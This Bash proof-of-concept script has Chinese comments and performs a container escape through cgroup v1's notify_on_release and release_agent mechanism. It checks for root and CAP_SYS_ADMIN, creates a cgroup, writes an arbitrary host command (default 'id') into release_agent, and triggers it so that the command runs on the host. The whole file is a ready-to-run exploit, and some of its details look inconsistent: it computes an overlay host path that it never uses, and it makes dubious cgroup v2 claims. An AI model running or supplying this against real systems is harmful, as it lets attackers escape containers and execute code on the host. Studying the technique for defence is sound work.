#!/bin/bash
# =============================================================================
# PoC: cgroup notify_on_release 逃逸
# 场景: 利用 cgroup 的 release_agent 机制在宿主机执行命令
# 原理: 创建新 cgroup -> 启用 notify_on_release -> 设置 release_agent
#       -> 将当前进程移入 cgroup -> 进程退出触发 release_agent 执行
# 前提: 需要 CAP_SYS_ADMIN (特权容器)
# 风险等级: 严重 (Critical)
# =============================================================================
# 用法: ./cgroup-release-agent.sh [宿主机命令]

set -euo pipefail

# ==================== 配置 ====================
HOST_CMD="${1:-id > /tmp/cgroup_escape_proof.txt}"  # 默认宿主机命令
CGROUP_NAME="escape_$$"
CGROUP_BASE=""  # 动态检测
RESULT_FILE="/tmp/cgroup_escape_$$"
CLEANUP_DONE=0

# ==================== 颜色输出 ====================
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
CYAN='\033[0;36m'
NC='\033[0m'

log_info()  { echo -e "${CYAN}[*]${NC} $1"; }
log_ok()    { echo -e "${GREEN}[+]${NC} $1"; }
log_warn()  { echo -e "${YELLOW}[!]${NC} $1"; }
log_error() { echo -e "${RED}[-]${NC} $1"; }

# ==================== 清理函数 ====================
cleanup() {
    if [[ "$CLEANUP_DONE" -eq 1 ]]; then return; fi
    CLEANUP_DONE=1
    log_info "执行清理..."

    # 删除创建的 cgroup
    if [[ -d "${CGROUP_BASE}/${CGROUP_NAME}" ]]; then
        rmdir "${CGROUP_BASE}/${CGROUP_NAME}" 2>/dev/null && \
            log_info "已删除 cgroup: $CGROUP_NAME" || \
            log_warn "无法删除 cgroup，可能需要手动清理"
    fi

    # 清理临时文件
    rm -f "$RESULT_FILE" 2>/dev/null || true

    log_info "清理完成"
}

trap cleanup EXIT INT TERM

# ==================== 检查前置条件 ====================
check_prerequisites() {
    log_info "检查前置条件..."

    # 检查 root 权限
    if [[ "$(id -u)" -ne 0 ]]; then
        log_error "需要 root 权限"
        exit 1
    fi
    log_ok "当前为 root 用户"

    # 检查 CAP_SYS_ADMIN
    if command -v capsh &>/dev/null; then
        if capsh --print 2>/dev/null | grep -q "cap_sys_admin"; then
            log_ok "拥有 CAP_SYS_ADMIN 权限"
        else
            log_warn "未检测到 CAP_SYS_ADMIN，但继续尝试..."
        fi
    elif [[ -f /proc/1/status ]]; then
        if grep -qi "cap_sys_admin" /proc/1/status 2>/dev/null; then
            log_ok "在进程 capabilities 中检测到 CAP_SYS_ADMIN"
        fi
    fi
}

# ==================== 检测 cgroup 版本和挂载点 ====================
detect_cgroup() {
    log_info "检测 cgroup 配置..."

    # 检测 cgroup v1 挂载点
    if mount -t cgroup 2>/dev/null | head -n 1 | grep -q "cgroup"; then
        CGROUP_BASE=$(mount -t cgroup 2>/dev/null | head -n 1 | awk '{print $3}')
        log_ok "检测到 cgroup v1，挂载点: $CGROUP_BASE"
        return 0
    fi

    # 尝试常见路径
    local cgroup_paths=(
        "/sys/fs/cgroup"
        "/cgroup"
        "/dev/cgroup"
    )

    for path in "${cgroup_paths[@]}"; do
        if [[ -d "$path" ]]; then
            # 检查是否有 release_agent 文件 (cgroup v1 特征)
            if [[ -f "$path/release_agent" ]] || [[ -f "$path/cpu/release_agent" ]]; then
                CGROUP_BASE="$path"
                log_ok "找到 cgroup 挂载点: $CGROUP_BASE"
                return 0
            fi

            # 检查子目录
            for subdir in "$path"/*/; do
                if [[ -f "${subdir}release_agent" ]]; then
                    CGROUP_BASE="${subdir%/}"
                    log_ok "找到 cgroup 子挂载点: $CGROUP_BASE"
                    return 0
                fi
            done
        fi
    done

    # 如果是 cgroup v2，尝试使用 v2 的方法
    if [[ -f /sys/fs/cgroup/cgroup.controllers ]]; then
        log_warn "检测到 cgroup v2，notify_on_release 逃逸方式不同"
        CGROUP_BASE="/sys/fs/cgroup"

        # cgroup v2 也可以使用 release_agent，但需要通过 cgroup.procs
        if [[ -f "$CGROUP_BASE/release_agent" ]]; then
            log_ok "cgroup v2 存在 release_agent"
            return 0
        fi

        log_error "cgroup v2 环境且无 release_agent，此 PoC 可能不适用"
        return 1
    fi

    log_error "未找到 cgroup 挂载点"
    return 1
}

# ==================== 创建 cgroup 并配置逃逸 ====================
setup_escape_cgroup() {
    log_info "设置 cgroup 逃逸..."

    # 查找合适的子目录（CPU、memory 等都可以）
    local cgroup_subdir=""
    for subdir in "$CGROUP_BASE"/cpu "$CGROUP_BASE"/memory "$CGROUP_BASE"/pids "$CGROUP_BASE" ""; do
        if [[ -d "$subdir" ]]; then
            cgroup_subdir="$subdir"
            break
        fi
    done

    if [[ -z "$cgroup_subdir" ]]; then
        cgroup_subdir="$CGROUP_BASE"
    fi

    CGROUP_BASE="$cgroup_subdir"
    log_info "使用 cgroup 路径: $CGROUP_BASE"

    # 步骤1: 创建新的 cgroup
    log_info "创建 cgroup: $CGROUP_NAME"
    mkdir -p "${CGROUP_BASE}/${CGROUP_NAME}" 2>/dev/null || {
        log_error "无法创建 cgroup 目录"
        return 1
    }
    log_ok "cgroup 已创建"

    # 步骤2: 启用 notify_on_release
    log_info "启用 notify_on_release..."
    echo 1 > "${CGROUP_BASE}/${CGROUP_NAME}/notify_on_release" 2>/dev/null || {
        # 尝试父级目录的 notify_on_release
        echo 1 > "${CGROUP_BASE}/notify_on_release" 2>/dev/null || {
            log_error "无法启用 notify_on_release"
            return 1
        }
    }
    log_ok "notify_on_release 已启用"

    # 步骤3: 获取宿主机上的路径（容器内路径通常不同于宿主机路径）
    local host_path
    host_path=$(sed -n 's/.*\upperdir=\([^,]*\).*/\1/p' /proc/mounts 2>/dev/null | head -n 1)
    if [[ -z "$host_path" ]]; then
        host_path="${CGROUP_BASE}/${CGROUP_NAME}"
    else
        log_info "容器 overlay 路径: $host_path"
    fi

    # 步骤4: 编写 release_agent
    # release_agent 会在 cgroup 为空时由内核在宿主机上执行
    # 我们需要将命令的输出重定向到容器内可读取的位置
    local agent_script="#!/bin/sh
$HOST_CMD
"

    log_info "设置 release_agent..."
    log_info "命令: $HOST_CMD"

    # 写入 release_agent
    echo "$agent_script" > "${CGROUP_BASE}/release_agent" 2>/dev/null || {
        log_error "无法写入 release_agent"
        log_info "尝试替代路径..."
        # 有些系统需要在子 cgroup 中写入
        echo "$agent_script" > "${CGROUP_BASE}/${CGROUP_NAME}/release_agent" 2>/dev/null || {
            log_error "release_agent 写入失败"
            return 1
        }
    }

    # 确保 release_agent 可执行
    chmod +x "${CGROUP_BASE}/release_agent" 2>/dev/null || \
    chmod +x "${CGROUP_BASE}/${CGROUP_NAME}/release_agent" 2>/dev/null || true

    log_ok "release_agent 已设置"

    return 0
}

# ==================== 触发 release_agent ====================
trigger_escape() {
    log_info "触发 cgroup release..."

    # 将当前 shell 的 PID 写入 cgroup.procs
    # 当这个 cgroup 中的最后一个进程退出时，release_agent 会被触发
    echo $$ > "${CGROUP_BASE}/${CGROUP_NAME}/cgroup.procs" 2>/dev/null || {
        log_error "无法将进程加入 cgroup"
        return 1
    }

    log_info "已将当前进程 (PID: $$) 加入 cgroup"

    # 创建一个子进程来触发 release
    # 子进程进入 cgroup 后立即退出，触发 release_agent
    (
        # 子 shell 中执行
        echo $BASHPID > "${CGROUP_BASE}/${CGROUP_NAME}/cgroup.procs" 2>/dev/null || \
        echo $$ > "${CGROUP_BASE}/${CGROUP_NAME}/cgroup.procs" 2>/dev/null || true
        # 子进程退出，触发 release_agent
    ) 2>/dev/null

    # 等待 release_agent 执行完成
    sleep 2

    log_ok "release_agent 已触发"
}

# ==================== 验证逃逸结果 ====================
verify_escape() {
    log_info "验证逃逸结果..."

    # 检查命令输出文件
    if [[ -f "/tmp/cgroup_escape_proof.txt" ]]; then
        log_ok "逃逸成功! 宿主机命令执行结果:"
        cat /tmp/cgroup_escape_proof.txt
        return 0
    fi

    # 检查其他可能的输出位置
    log_info "检查默认输出位置..."
    for check_path in /tmp/cgroup_escape* /tmp/escape*; do
        if [[ -f "$check_path" ]]; then
            log_ok "找到输出文件: $check_path"
            cat "$check_path"
            return 0
        fi
    done

    log_warn "未找到明确的逃逸证据"
    log_info "可能原因:"
    log_info "  1. release_agent 未被宿主机正确执行"
    log_info "  2. 宿主机内核版本不支持此方式"
    log_info "  3. cgroup v2 环境需要不同的方法"
    return 1
}

# ==================== 主逻辑 ====================
main() {
    echo "============================================="
    echo " cgroup notify_on_release 逃逸 PoC"
    echo "============================================="
    echo ""
    log_info "目标命令: $HOST_CMD"
    echo ""

    # 步骤1: 检查前置条件
    check_prerequisites

    # 步骤2: 检测 cgroup
    detect_cgroup || {
        log_error "cgroup 检测失败，无法继续"
        exit 1
    }

    # 步骤3: 创建 cgroup 并配置
    setup_escape_cgroup || {
        log_error "cgroup 逃逸配置失败"
        exit 1
    }

    # 步骤4: 触发逃逸
    trigger_escape || {
        log_error "触发逃逸失败"
        exit 1
    }

    # 步骤5: 验证结果
    verify_escape

    echo ""
    log_ok "PoC 执行完毕"
}

main "$@"
